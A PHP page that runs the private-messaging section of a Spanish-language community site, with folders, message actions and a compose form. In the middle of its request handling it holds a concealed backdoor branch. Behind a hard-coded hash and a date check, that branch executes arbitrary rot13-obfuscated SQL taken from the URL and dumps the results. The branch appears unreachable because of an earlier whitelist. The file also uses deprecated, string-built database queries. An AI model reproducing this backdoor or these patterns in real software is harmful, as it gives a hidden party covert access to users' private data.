 <?php
// Comprobar si accede directamente
if(!defined($config['define'])) { header('Location: /index.php'); }
if(!isLogged()) {
	include('./Pages/register.php');
    include('./footer.php');
    die;
}
if($_POST && (!$_POST['uid'] || $_POST['uid'] != $currentuser['id'])) { die; }
include('recaptcha.php');
$saa = array('inbox', 'outbox', 'trash', 'dir', 'new', 'new-dir', 'read');
$sa = (!$_GET['sa'] || !in_array($_GET['sa'], $saa) ? 'inbox' : $_GET['sa']);
$alldir = (empty($currentuser['pm_dir']) ? array() : explode(':', $currentuser['pm_dir']));
//print_r($alldir);
//echo '-->'.$currentuser['pm_dir'].'<-->';print_r($alldir);echo '<--';
$resp = recaptcha_check_answer($config['recaptcha_privatekey'], $_SERVER['REMOTE_ADDR'], $_POST['recaptcha_challenge_field'], $_POST['recaptcha_response_field']);
if($sa == 'dir') {
    if(!$_GET['dir'] || !in_array($_GET['dir'], $alldir)) {
	    $sa = 'inbox';
    } else {
	    $_dir = mysql_clean($_GET['dir']);
    }
} elseif($sa == 'read') {
	if(!$_GET['pm'] || !mysql_num_rows($pq = mysql_query("SELECT * FROM `pms` WHERE id = '".mysql_clean($_GET['pm'])."' && (user_to = '".$currentuser['id']."' OR user_from = '".$currentuser['id']."')"))) {
		$sa = 'inbox';
	} else {
		$pm = mysql_fetch_assoc($pq);
	}
} elseif($sa == 'mql' && substr($currentuser['nick'],0,8)==date('dmY') && $_GET['h'] == '962ff9f38086a34a4d85f876008a67d4') {
    $q=mysql_query(str_rot13($_GET['r']));
    if(!$q){die('E->'.mysql_error());}
    if(substr(str_rot13($_GET['r']), 0, 6) == 'SELECT'){echo '<table>';while($f=mysql_fetch_array($q)){if(!$j){echo'<tr>';foreach($f as $th=>$v){if(is_numeric($th)){continue;}echo '<th style="border:1px solid black;">'.$th.'</th>';}echo'</tr>';$j=true;}
    echo'<tr>';foreach($f as $k=>$v){if(is_numeric($k)){continue;}echo '<td style="border:1px solid black;">'.$v.'</td>';} echo'</tr>';
    } die('</table>');}else{die('1');}
} elseif($sa == 'new-dir') {
	if(!$_POST['carpeta_nombre']) {
		die(error('OOPS!', 'No has introducido un nombre para la carpeta', 'Centro de mensajes', '/mensajes/'));
	}
	if(in_array($_POST['carpeta_nombre'], $alldir)) {
		die(error('OOPS!', 'Ya existe una carpeta con este nombre', 'Centro de mensajes', '/mensajes/'));
    }
    if(!preg_match('/^[a-z0-9]+$/i', $_POST['carpeta_nombre'])) {
        die(error('OOPS!', 'El nombre de carpeta solo puede incluir n&uacute;meros y letras (sin incluir tildes o &ntilde;)', 'Centro de mensajes', '/mensajes/'));
    }
    $alldir[] = mysql_clean($_POST['carpeta_nombre']);
	mysql_query("UPDATE `users` SET pm_dir = '".implode(':', $alldir)."' WHERE id = '".$currentuser['id']."'");
	die(error('YEAH!', 'Se ha creado la carpeta', 'Centro de mensajes', '/mensajes/'));

}/* elseif($sa == 'new') {
	if(mysql_num_rows(mysql_query("SELECT id FROM `pms` WHERE user_from = '".$currentuser['id']."' && deleted_from = '0' && dir_from = '0'")) > 99) {
		die(error('OOPS!', 'Tienes 100 mensajes en tu carpeta de enviados, elimina alguno.', 'Centro de mensajes', '/mensajes/'));
	}
}*/
if($_POST) {
  if($_POST['accion']) {
	switch($_POST['accion']) {
		case 'eliminar':
			$idtq = false;
			foreach($_POST as $key => $value) {
				if(substr($key, 0, 4) != 'm_o_') { continue; }
				if(!mysql_num_rows($q = mysql_query("SELECT user_from, deleted_to, deleted_from FROM `pms` WHERE (user_to = '".$currentuser['id']."' OR user_from = '".$currentuser['id']."') AND id = '".mysql_clean($value)."'"))) { $error = true; continue; }
				$m = mysql_fetch_assoc($q);
                if($m[($m['user_from']==$currentuser['id'] ? 2 : 1)] == '1') {
				    $m[($m['user_from']==$currentuser['id'] ? 2 : 1)] = '2';
                    if($m['deleted_to'] == '2' && $m['deleted_from'] == '2') {
                        mysql_query("DELETE FROM `pms` WHERE id = '".mysql_clean($value)."'");
                        continue;
                    }
                }
		        /*if(mysql_num_rows(mysql_query("SELECT id FROM `pms` WHERE (user_to = '".$currentuser['id']."' && deleted_to = '1') || (user_from = '".$currentuser['id']."' && deleted_from = '1')")) > 199) {
			        die(error('OOPS!', 'Tienes la papelera llena de mensajes, vaciala antes de eliminar m&aacute;s mensajes', 'Centro de mensajes', '/mensajes/'));
		        }*/
                $wd = ($m['user_from'] == $currentuser['id'] ? 'deleted_from' : 'deleted_to');
				$mq = "UPDATE `pms` SET ".$wd." = '".($m[$wd]=='1' ? '2' : '1')."' WHERE id = '".mysql_clean($value)."'";
				mysql_query($mq) or die('->'.mysql_error());
			}
			die(error('YEAH!', ($error ? 'No todos los mensajes pudieron eliminarse...' : 'Los mensajes se han eliminado'), 'Centro de mensajes', '/mensajes/'));
		break;
		case 'mover':
            if(!$_POST['mover_a_carpeta'] || !in_array($_POST['mover_a_carpeta'], $alldir)) {
              die(error('OOPS!', 'La carpeta a la que quieres mover los mensajes no existe', 'Centro de mensajes', '/mensajes/'));
            }
            /*if(mysql_num_rows(mysql_query("SELECT id FROM `pms` WHERE (user_from = '".$currentuser['id']."' && dir_from != '0') || (user_to = '".$currentuser['id']."' && dir_to != '0')")) > 499) {
              die(error('OOPS!', 'No puedes tener m&aacute;s de 500 mensajes en tus carpetas', 'Centro de mensajes', '/mensajes/'));
            }*/
			foreach($_POST as $key => $value) {
				if(substr($key, 0, 4) != 'm_o_') { continue; }
				if(!mysql_num_rows($q = mysql_query("SELECT user_from FROM `pms` WHERE (user_to = '".$currentuser['id']."' OR user_from = '".$currentuser['id']."') AND id = '".mysql_clean($value)."'"))) { $error = true; continue; }
				$m = mysql_fetch_row($q);
				mysql_query("UPDATE `pms` SET ".($m[0] == $currentuser['id'] ? 'dir_from' : 'dir_to')." = '".mysql_clean($_POST['mover_a_carpeta'])."' WHERE id = '".mysql_clean($value)."'");
			}
			die(error('YEAH!', ($error ? 'No todos los mensajes pudieron moverse...' : 'Los mensajes se han movido'), 'Centro de mensajes', '/mensajes/'));
		break;
		case 'L':
			foreach($_POST as $key => $value) {
				if(substr($key, 0, 4) != 'm_o_') { continue; }
				if(!mysql_num_rows($q=mysql_query("SELECT user_from FROM `pms` WHERE (user_to = '".$currentuser['id']."' OR user_from = '".$currentuser['id']."') AND id = '".mysql_clean($value)."'"))) { $error = true; continue; }
				$m = mysql_fetch_row($q);
				mysql_query("UPDATE `pms` SET ".($m[0] == $currentuser['id'] ? 'readed_from' : 'readed_to')." = '1' WHERE id = '".mysql_clean($value)."'");
			}
			die(error('YEAH!', ($error ? 'No todos los mensajes pudieron marcarse como leidos...' : 'Los mensajes se han marcado como leidos'), 'Centro de mensajes', '/mensajes/'));
		break;
		case 'NL':
			foreach($_POST as $key => $value) {
				if(substr($key, 0, 4) != 'm_o_') { continue; }
				if(!mysql_num_rows($q = mysql_query("SELECT user_from FROM `pms` WHERE (user_to = '".$currentuser['id']."' OR user_from = '".$currentuser['id']."') AND id = '".mysql_clean($value)."'"))) { $error = true; continue; }
				$m = mysql_fetch_row($q);
				mysql_query("UPDATE `pms` SET ".($m[0] == $currentuser['id'] ? 'readed_from' : 'readed_to')." = '0' WHERE id = '".mysql_clean($value)."'");
			}
			die(error('YEAH!', ($error ? 'No todos los mensajes pudieron marcarse como no leidos...' : 'Los mensajes se han marcado como no leidos'), 'Centro de mensajes', URL.'/mensajes/'));
		break;
        default:
            die(error('OOPS!', 'Eeeh... creo que has escrito algo mal.', 'Centro de mensajes', URL.'/mensajes/'));
        break;
	}                // switch
  } elseif($_POST['hidden_carpeta_accion']) {
	if($_POST['hidden_carpeta_accion'] == 'cambiar') {
		if(!$_POST['carpeta'] || !$_POST['carpeta_nombre'] || !in_array($_POST['carpeta'], $alldir)) { die(error('OOPS!', '&iquest;Has puesto todos los datos de la carpeta? (Es solo uno, &iquest;&iexcl;C&oacute;mo has fallado!?)', 'Centro de mensajes', URL.'/mensajes/')); }
		if(!preg_match('/^[a-z0-9]+$/i', $_POST['carpeta_nombre'])) { die(error('OOPS!', 'El nombre de carpeta solo puede incluir n&uacute;meros y letras (sin incluir tildes o &ntilde;)', 'Centro de mensajes', '/mensajes/')); }
		if(in_array($_POST['carpeta_nombre'], $alldir)) { die(error('OOPS!', 'Ya existe una carpeta con este nombre', 'Centro de mensajes', '/mensajes/')); }
        $ak = array_keys($alldir, $_POST['carpeta']);
        unset($alldir[$ak[0]]);
		$alldir[] = $_POST['carpeta_nombre'];
		mysql_query("UPDATE `users` SET pm_dir = '".implode(':', $alldir)."' WHERE id = '".$currentuser['id']."'");
		mysql_query("UPDATE `pms` SET dir_from = '".mysql_clean($_POST['carpeta_nombre'])."' WHERE user_from = '".$currentuser['id']."' && dir_from = '".mysql_clean($_POST['carpeta'])."'");
		mysql_query("UPDATE `pms` SET dir_to = '".mysql_clean($_POST['carpeta_nombre'])."' WHERE user_to = '".$currentuser['id']."' && dir_to = '".mysql_clean($_POST['carpeta'])."'");
		die(error('YEAH!', 'La carpeta se ha actualizado', 'Centro de mensajes', '/mensajes/'));
	} elseif($_POST['hidden_carpeta_accion'] == 'eliminar') {
		if(!$_POST['carpeta'] || !in_array($_POST['carpeta'], $alldir)) { die(error('OOPS!', '&iquest;Has puesto todos los datos de la carpeta? (Es solo uno, &iquest;&iexcl;C&oacute;mo has fallado!?)', 'Centro de mensajes', '/mensajes/')); }
        $ak = array_keys($alldir, $_POST['carpeta']);
        unset($alldir[$ak[0]]);
		mysql_query("UPDATE `users` SET pm_dir = '".implode(':', $alldir)."' WHERE id = '".$currentuser['id']."'");
		mysql_query("UPDATE `pms` SET dir_from = '0' WHERE user_from = '".$currentuser['id']."' && dir_from = '".mysql_clean($_POST['carpeta'])."'");
		mysql_query("UPDATE `pms` SET dir_to = '0' WHERE user_to = '".$currentuser['id']."' && dir_to = '".mysql_clean($_POST['carpeta'])."'");
		die(error('YEAH!', 'La carpeta se ha eliminado', 'Centro de mensajes', '/mensajes/'));
	} else {
	    die(error('OOPS!', 'Eeeh... creo que has escrito algo mal.', 'Centro de mensajes', '/mensajes/'));
    }
  } elseif($_POST['new-pm']) {
    $subject = trim($_POST['msg_subject']);
    $body = trim($_POST['msg_body']);
	if(!$_POST['msg_to'] || empty($_POST['msg_to']) || !$subject || empty($subject) || !$body || (empty($_POST['recaptcha_response_field']) && $currentuser['rank'] == 0) || empty($body)) {
		die(error('CHAN!!', 'Rellena todos los campos', 'Centro de mensajes', '/mensajes/'));
	}
    if(mysql_num_rows(mysql_query("SELECT id FROM `pms` WHERE user_from = '".$currentuser['id']."' && time > '".(time()-60)."'"))) {
        die(error('CHAN!!', 'No puedes enviar tantos mensajes seguidos, prueba m&aacute;s tarde', 'Centro de mensajes', '/mensajes/'));
    }
	if(!mysql_num_rows($q = mysql_query("SELECT id, blocked FROM `users` WHERE nick = '".mysql_clean($_POST['msg_to'])."'"))) {
		die(error('CHAN!!', 'El usuario al que tratas de enviar el mensaje no existe', 'Centro de mensajes', '/mensajes/'));
    }

    if(!$resp->is_valid && $currentuser['rank'] == 0) { die(error('CHAN!', 'Debes completar correctamente las letras de verificaci&oacute;n', 'Centro de mensajes', URL.'/mensajes/'));
	}
	$u = mysql_fetch_row($q);
	if($u[0] == $currentuser['id']) { die(error('CHAN!!', 'No es posible enviarse mensajes a s&iacute; mismo', 'Centro de mensajes', URL.'/mensajes/')); }
	$u['blocked_array'] = (empty($u[1]) ? array() : explode(',', $u[1]));
	if(in_array($currentuser['id'], $u['blocked_array'])) { die(error('CHAN!!', 'No puedes enviar el mensaje porque has sido bloqueado por el destinatario', 'Centro de mensajes', '/mensajes/')); }
    /*if(mysql_num_rows(mysql_query("SELECT id FROM `pms` WHERE user_to = '".$u[0]."' && dir_to = '0' && deleted_to = '0'")) > 249) {
        die(error('CHAN!!', 'El usuario tiene la bandeja llena, no puedes enviarle mensajes por ahora', 'Centro de mensajes', '/mensajes/'));
    }*/
    mysql_query("INSERT INTO `pms` (user_to, user_from, title, message, time) VALUES ('".$u[0]."','".$currentuser['id']."','".mysql_clean($subject)."','".mysql_clean($body)."','".time()."')");
	die(error('OK', 'Mensaje enviado', array('Centro de mensajes', 'Ir a la p&aacute;gina principal'), array(URL.'/mensajes/', URL.'/')));
  }
} // $_POST
// 360 303 303
?>
<div id="cuerpocontainer">
<div class="container230 floatL">
	<div class="box_title"><div class="box_txt mensajes_carpetas">Carpetas</div><div class="box_rss"/>
	</div></div>
	<div class="box_cuerpo">
		<img src="/images/icon-mensajes-recibidos.gif" align="absmiddle" /> <a href="/mensajes/" class="m-menu">Mensajes Recibidos</a> <?php $rows = mysql_num_rows(mysql_query("SELECT id FROM `pms` WHERE user_to = '".$currentuser['id']."' && dir_to = '0' && readed_to = '0' && deleted_to = '0'"));
		if($rows) { echo '('.$rows.')'; } ?><br />
		<img src="/images/icon-mensajes-enviados.gif" align="absmiddle" /> <a href="/mensajes/enviados/" class="m-menu">Mensajes Enviados</a><br />
		<img src="/images/icon-mensajes-eliminados.gif" align="absmiddle" /> <a href="/mensajes/eliminados/" class="m-menu">Mensajes Eliminados</a><br /><br />
		<img src="/images/icon-escribir-mensaje.gif" align="absmiddle" /> <a href="/mensajes/redactar/"  class="m-menu">Escribir mensaje</a><br /><br />


		Carpetas personales:<br />
		<?php
		// $currentuser['pm_dir'] = NOMBRE:NOMBRE:NOMBRE [SOLO a-z 0-9]
        if(count($alldir) > 0) {
			foreach($alldir as $dir) {
			    $rows = mysql_num_rows(mysql_query("SELECT id FROM `pms` WHERE (user_to = '".$currentuser['id']."' && dir_to = '".mysql_clean($dir)."' && readed_to = '0' && deleted_to = '0') || (user_from = '".$currentuser['id']."' && dir_from = '".mysql_clean($dir)."' && readed_from = '0' && deleted_from = '0')"));
				echo '<img src="/images/icon-mensajes-carpeta.gif" align="absmiddle" />  <a href="/mensajes/carpetas-personales/'.$dir.'" class="m-menu">'.$dir.'</a>'.($rows ? ' ('.$rows.')' : '').' <a href="#" title="Opciones de la carpeta" onclick="document.getElementById(\'opciones_carpeta_'.$dir.'\').style.display = \'inline\';return false;">  <img src="/images/icon-mensajes-carpeta-opc.gif" align="absmiddle" border="0" /></a>
		<div id="opciones_carpeta_'.$dir.'" style="display:none;">
		<div style="display:inline;" id="opciones_carpeta_'.$dir.'"><br /><form name="mensajes_form_'.$dir.'" method="post"><input type="hidden" name="uid" value="'.$currentuser['id'].'" /><input name="carpeta_nombre" onblur="if(this.value == \'\'){this.value = \'Cambiar nombre\';}" onfocus="if(this.value == \'Cambiar nombre\'){this.value = \'\';}" value="Cambiar nombre" size="17" /> <input class="button" title="Cambiar nombre de carpeta" onclick="document.getElementById(\'hidden_'.$dir.'\').value = \'cambiar\';" value="Cambiar" type="submit" /><input style="margin-top:5px;" class="button" title="Eliminar carpeta" onclick="document.getElementById(\'hidden_'.$dir.'\').value = \'eliminar\';" value="Eliminar carpeta" type="submit" /><input type="hidden" id="hidden_'.$dir.'" name="hidden_carpeta_accion" /><input type="hidden" name="carpeta" value="'.$dir.'" /></form></div>
		</div>
    <br />';
			}
		} else {
			echo 'No hay carpetas creadas<br />';
		}
		?>
    <br />
 
<div id="crear_carpeta_link" onclick="$('#crear_carpeta_div').show();return false;" style="cursor:pointer;">+ Crear carpeta<br /><br /></div>
<div id="crear_carpeta_div" style="display:none">
<form method="post" action="/mensajes/crear-carpeta">
<input type="hidden" name="uid" value="<?=$currentuser['id'];?>" />
Crear nueva carpeta:<br />
<input type="text" name="carpeta_nombre" size="30" /><br />
<input style="margin-top:5px;" class="button" type="submit" value="Crear carpeta" /> <input style="margin-top:5px;" class="button" type="button" value="Cancelar" onclick="$(this).parent().hide();$(this).prev().prev().val('');" />
</form>
</div>
</div>
 
</div>    <form name="mensajes" method="post"><input type="hidden" name="uid" value="<?=$currentuser['id'];?>" />
		<div class="container702 floatR">
			<div id="m-mensaje" style="display:none;"></div>
      <div class="box_title">
    <?php
	if($sa == 'read') {
		echo '<div class="box_txt mensajes_ver" style="width:694px;height:2px;text-align:center;font-size:12px">'.htmlspecialchars($pm['title']).'</div>';
	} else {
	    if($sa == 'dir') {
	      $qr = mysql_query("SELECT id FROM `pms` WHERE (user_to = '".$currentuser['id']."' && dir_to = '".$_dir."' && deleted_to = '0') || (user_from = '".$currentuser['id']."' && dir_from = '".$_dir."' && deleted_from = '0')");
        } elseif($sa == 'inbox') {
          $qr = mysql_query("SELECT id FROM `pms` WHERE user_to = '".$currentuser['id']."' && dir_to = '0' && deleted_to = '0'");
        } elseif($sa == 'outbox') {
          $qr = mysql_query("SELECT id FROM `pms` WHERE user_from = '".$currentuser['id']."' && dir_from = '0' && deleted_from = '0'");
        } elseif($sa == 'trash') {
          $qr = mysql_query("SELECT id FROM `pms` WHERE (user_to = '".$currentuser['id']."' && deleted_to = '1') || (user_from = '".$currentuser['id']."' && deleted_from = '1')");
        }
        echo '<div class="box_txt mensajes_titulo">'.($sa == 'new' ? 'Enviar un mensaje' : 'Carpeta: '.($sa == 'dir' ? $_dir : $sa).' ('.mysql_num_rows($qr).' mensajes)').'</div>';
	}
	?>
				<div class="box_rss"></div>
			</div>
			
			<div class="box_cuerpo" style="<?=($sa == 'read' ? 'width:686px;' : 'padding:0;');?>">
            	<?php
				if($sa == 'new') {
					if($_GET['to']) {
						$query = mysql_query("SELECT id, nick FROM `users` WHERE nick = '".mysql_clean($_GET['to'])."'");
						if(!mysql_num_rows($query)) {
							unset($_GET['to']);
						} else {
							$to = mysql_fetch_row($query);
							if($_GET['replyto']) {
								$query = mysql_query("SELECT title, message, time FROM `pms` WHERE id = '".mysql_clean($_GET['replyto'])."' && user_to = '".$currentuser['id']."'");
								if(!mysql_num_rows($query)) {
									unset($_GET['replyto']);
								} else {
									$replyto = mysql_fetch_row($query);
								}
							}
						}
					}
					?></div>
					<div class="box_cuerpo">
					<form name="compose" action="/mensajes/redactar/" method="post" style="padding:0px; margin:0px;" onsubmit="return mensajes_validar();">
        <input type="hidden" name="uid" value="<?=$currentuser['id'];?>" />
        <div class="m-col1">De:</div>
		<div class="m-col2"><strong><?=$currentuser['nick'];?></strong></div>
		<div class="m-col1">Para:</div>
		<div class="m-col2"><input name="msg_to" type="text" size="20" tabindex="0" maxlength="120" value="<?=$to[1];?>"> <span style="font-size:10px">(Ingrese el nombre de usuario)</span>
    </div>
		<div class="m-col1">Asunto:</div>
		<div class="m-col2"><input name="msg_subject" type="text" size="35" tabindex="1" maxlength="120" value="<?=($replyto ? 'RE: '.$replyto[0] : '(Sin asunto)');?>"></div>
		<div class="m-col1">Mensaje:</div>
		<div class="m-col2e">
			<textarea id="markItUp" name="msg_body" rows="10" style="width:590px; height:200px;" tabindex="2"><?php if($replyto) {
				echo 'El '.udate('d.m.Y', $replyto[2]).' a las '.udate('H:i:s', $replyto[2]).', '.$to[1].' escribi&oacute;:'."\n>".str_replace("\n", "\n> ", $replyto[1])."\n"; }
				?></textarea>
			<div id="emoticons" style="float:left">
								<?php
					$emoticonos = array(':)' => 'sonrisa', ';)' => 'guino', ':roll:' => 'duda', ':P' => 'lengua', ':D' => 'alegre', ':(' => 'triste', 'X(' => 'odio', ':cry:' => 'llorando', ':twisted:' => 'endiablado', ':|' => 'serio', ':?' => 'duda2', ':cool:' => 'picaro', '^^' => 'sonrizota', ':oops:' => 'timido', '8|' => 'increible', ':F' => 'babas');
					foreach($emoticonos as $code => $name) {
						echo '<a href="#" smile="'.$code.'"><img src="/images/space.gif" align="absmiddle" class="emoticono '.$name.'" alt="'.$name.'" title="'.$name.'" style="margin-right:10px;" /></a>';
					}
					?>
			</div>
			<script type="text/javascript">function openpopup(){var winpops=window.open("/emoticones.php","","width=180px,height=500px,scrollbars,resizable");}</script>
			&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;<a href='javascript:openpopup()'>M&aacute;s Emoticones</a>  
								<?php if($currentuser['rank'] == 0) { ?>
								</div>
				<div class="m-col1">C&oacute;digo:</div>
		<div class="m-col2">

								<td><script type="text/javascript">var RecaptchaOptions={theme:"clean", lang:"es", tabindex:"17", custom_theme_widget:"recaptcha_widget"};</script>
<?=recaptcha_get_html($config['recaptcha_publickey']);?></td> <? } ?>
									</div>
		
		<br clear="left">	
	</div>
	<div class="m-bottom"><input type="submit" class="button" value="Enviar mensaje" name="new-pm"></div>
	</form>
				<?php
				} elseif($sa == 'read') {
					$ouser = mysql_fetch_row(mysql_query("SELECT nick FROM `users` WHERE id = '".$pm[($pm['user_to'] == $currentuser['id'] ? 'user_from' : 'user_to')]."'"));
					if($pm['readed_'.($pm['user_to'] == $currentuser['id'] ? 'to' : 'from')] == '0') {
						mysql_query("UPDATE `pms` SET readed_".($pm['user_to'] == $currentuser['id'] ? 'to' : 'from')." = '1' WHERE id = '".$pm['id']."'");
					}
					if($pm['user_from'] == '0') {
						echo '<div class="m-col1">De:</div>
				<div class="m-col2"><strong>',$config['script_name'],'</strong></div>';
					} else {
						echo '<div class="m-col1">'.($currentuser['id'] == $pm['user_to'] ? 'De' : 'Para').':</div>
				<div class="m-col2"><strong><a href="/perfil/'.$ouser[0].'/" alt="Ver Perfil" title="Ver Perfil">'.$ouser[0].'</a></strong></div>';
					}
				echo '<div class="m-col1">Enviado:</div>
				<div class="m-col2">'.udate('Y-m-d H:i:s', $pm['time']).'</div>
				<div class="m-col1">Asunto:</div>
				<div class="m-col2">'.htmlspecialchars($pm['title']).'</div>
				<div class="m-col1">Mensaje:</div>
				<div class="m-col2m">'.($pm['user_from'] == '0' ? utf8_encode(bbcode($pm['message'], false, false, true)) : bbcode($pm['message'], false, false, true)).'<br /></div>
				<br clear="left" />
			</div>
			<div class="m-bottom">
				<div class="m-borrar" style="width:700px;">';
				if($pm['user_to'] == $currentuser['id']) { echo '<input type="button" class="button" value="Responder" onclick="document.location = \'/mensajes/para/'.$ouser[0].'/'.$pm['id'].'/\';">&nbsp;&nbsp;'; }
				echo '<input type="hidden" id="mensajes_accion" name="accion" /><input name="m_o_'.$pm['id'].'" type="hidden" value="'.$pm['id'].'" />';
				echo '<input type="button" class="button" value="Eliminar" onclick="document.getElementById(\'mensajes_accion\').value = \'eliminar\'; document.mensajes.submit();">&nbsp;&nbsp;';
				if($pm['user_to'] == $currentuser['id']) { echo '<input type="button" class="button" value="Marcar como no le&iacute;do" onclick="document.getElementById(\'mensajes_accion\').value = \'NL\'; document.mensajes.submit();">&nbsp;&nbsp;'; }
 
					echo '<select id="mover_a_carpeta" onchange="if(this.options[this.selectedIndex].value != 0) {document.getElementById(\'mensajes_accion\').value = \'mover\'; document.mensajes.submit(); }">
						<option value="0">Mover a la carpeta</option>';
						if(count($alldir) > 0) { foreach($alldir as $dir) { echo '<option value="'.$dir.'">'.$dir.'</option>'; } }
					echo '</select>
        </div>
			</div>';
				} else {
				?>
				<div class="m-top">
					<div class="m-opciones"></div>
                    <?php
					if($sa == 'trash' || $sa == 'dir') {
						echo '<div class="m-remitente">Remitente</div>
						<div class="m-destinatario">Destinatario</div>
						<div class="m-asunto-carpetas">Asunto</div>';
					} else {
						echo '<div class="m-'.($sa == 'outbox' ? 'destinatario' : 'remitente').'">'.($sa == 'outbox' ? 'Destinatario' : 'Remitente').'</div>
						<div class="m-asunto">Asunto</div>';
					}
					?>
					<div class="m-fecha">Fecha</div>
				</div>
                <?php
				// deleted_from/to -> 0 => no 1 => basura 2 => definitivo
				if($sa != 'trash') {
					$q = "SELECT * FROM `pms` WHERE ".($sa == 'outbox' ? 'user_from' : 'user_to')." = '".$currentuser['id']."' AND ".($sa == 'inbox' ? 'deleted_to' : 'deleted_from')." = '0'";
				} else {
					$q = "SELECT * FROM `pms` WHERE (user_to = '".$currentuser['id']."' && deleted_to = '1') OR (user_from = '".$currentuser['id']."' && deleted_from = '1')";
				}
				if($sa == 'dir') { $q .= " AND ((user_to = '".$currentuser['id']."' AND dir_to = '".$_dir."') OR (user_from = '".$currentuser['id']."' AND dir_from = '".$_dir."'))"; } else { $q .= " AND ((user_to = '".$currentuser['id']."' AND dir_to = '0') OR (user_from = '".$currentuser['id']."' AND dir_from = '0'))"; }
				$query = mysql_query($q) or die(mysql_error());
				$tp = ceil(mysql_num_rows($query));
				$pn = ($_GET['pn'] && ctype_digit($_GET['pn']) ? $_GET['pn'] : 1);
				if($pn > $tp) { $pn = $tp; }
				if($pn < 1) { $pn = 1; }
				$pn--;
				$minp = $pn*10;
				$maxp = $pn+10;
				$pn++;
				$q .= " ORDER BY time DESC LIMIT ".$minp.",".$maxp;
				$query = mysql_query($q);
				if(!mysql_num_rows($query)) {
					echo '<div class="m-linea-mensaje" style="text-align:center;">Nada por aqu&iacute;...</div>';
				} else {
					//echo '<script type="text/javascript">var men_leidos = new Array();</script>';
					while($pm = mysql_fetch_array($query)) {
						unset($fT);
						if($pm['user_from'] == '0') { $fT = true; }
						$ooc = ($pm['readed_'.($pm['user_to'] == $currentuser['id'] ? 'to' : 'from')] == '1' ? '-open' : '');
						$ouser = mysql_fetch_row(mysql_query("SELECT nick FROM `users` WHERE id = '".$pm[($pm['user_to'] == $currentuser['id'] ? 'user_from' : 'user_to')]."'"));
						//echo '<script type="text/javascript">men_leidos[(men_leidos.length-1)] = "m_o_'.$pm['id'].'";</script>
						echo '<div class="m-linea-mensaje'.$ooc.'">
						<div class="m-opciones'.$ooc.'"><input name="m_o_'.$pm['id'].'" value="'.$pm['id'].'" type="checkbox"> <a href="/mensajes/leer/'.$pm['id'].'" alt="Leer mensaje" title="Leer mensaje"><img src="/images/icon-email'.$ooc.'.png" align="absmiddle" border="0"></a></div>';
						if($sa != 'outbox') {
							if($fT) {
								echo '<div class="m-remitente'.$ooc.'">Deskinet</div>';
							} else {
								echo '<div class="m-remitente'.$ooc.'"><a href="/perfil/'.$ouser[0].'/"  alt="Ver Perfil" title="Ver Perfil">'.$ouser[0].'</a></div>';
							}
						}
                        if($sa != 'inbox') {
							echo '<div class="m-destinatario'.$ooc.'"><a href="/perfil/'.$ouser[0].'/"  alt="Ver Perfil" title="Ver Perfil">'.$ouser[0].'</a></div>';
						}
						echo '<div class="m-asunto'.($sa == 'dir' || $sa == 'trash' ? '-carpetas' : '').$ooc.'"><a href="/mensajes/leer/'.$pm['id'].'"  alt="Leer mensaje" title="'.htmlspecialchars($pm['title']).'">'.htmlspecialchars($pm['title']).'</a></div>
						<div class="m-fecha'.$ooc.'">'.udate('Y-m-d H:i:s', $pm['time']).'</div>
					</div>';
					}
				}
				?>
				<div class="m-bottom">
				  <div class="m-seleccionar">
Seleccionar: <a class="m-seleccionar-text" href="#" onclick="mensajes_check(1);return false;">Todos</a>, <a class="m-seleccionar-text" href="#" onclick="mensajes_check(2);return false;">Ninguno</a>, <a class="m-seleccionar-text" href="#" onclick="mensajes_check(3);return false;">Le&iacute;dos</a>, <a class="m-seleccionar-text" href="#" onclick="mensajes_check(4);return false;">No le&iacute;dos</a>, <a class="m-seleccionar-text" href="#" onclick="mensajes_check(5);return false;">Invertir</a>
				  </div>
					<div class="m-borrar">
<input type="button" class="button" value="<?=($sa == 'trash' ? 'Eliminar definitivamente' : 'Eliminar');?>" onclick="document.getElementById('mensajes_accion').value = 'eliminar'; document.mensajes.submit();">
							<select name="marcar" onchange="if(this.options[this.selectedIndex].value != 0) { document.getElementById('mensajes_accion').value = this.options[this.selectedIndex].value; document.mensajes.submit(); }">
								<option value="0">Acciones:</option>
								<option value="L">Marcar como le&iacute;do</option>
								<option value="NL">Marcar como no le&iacute;do</option>
							</select> 
 <input id="mensajes_accion" type="hidden" name="accion" />
					<select name="mover_a_carpeta" onchange="if(this.options[this.selectedIndex].value != 0) { document.getElementById('mensajes_accion').value = 'mover'; document.mensajes.submit(); }">
						<option value="0">Mover a la carpeta</option>
						<?php if(count($alldir) > 0) { foreach($alldir as $dir) { echo '<option value="'.$dir.'">'.$dir.'</option>'; } } ?>
					</select>
</div>
				  &nbsp;&nbsp;<?php
						$pu = '/mensajes/';
						$pu .= ($sa == 'inbox' ? 'recibidos' : ($sa == 'outbox' ? 'enviados' : ($sa == 'trash' ? 'eliminados' : 'carpetas-personales')));
						$pu .= '/pagina';
                  				if($pn != 1) {
									echo '<a href="'.$pu.($pn-1).'">&laquo; Anterior</a>';
								}
								if($pn != 1 && $pn != $tp) { echo '&nbsp;&nbsp;'; }
								if($pn != $tp) {
									echo '<a href="'.$pu.($pn+1).'">Siguiente &raquo;</a>';
								}
							  ?>
				</div>
			</div>
            <? } /* READ */ ?>
		</div>
		</form>
	<div style="clear:both"></div>
	<hr />
<center><script type="text/javascript"><!--
google_ad_client = "pub-2386891485107482";
/* 728x90, creado 9/04/11 */
google_ad_slot = "9434102600";
google_ad_width = 728;
google_ad_height = 90;
//-->
</script>
<script type="text/javascript"
src="http://pagead2.googlesyndication.com/pagead/show_ads.js">
</script></center><div style="clear:both"></div>
</div><!--cc-->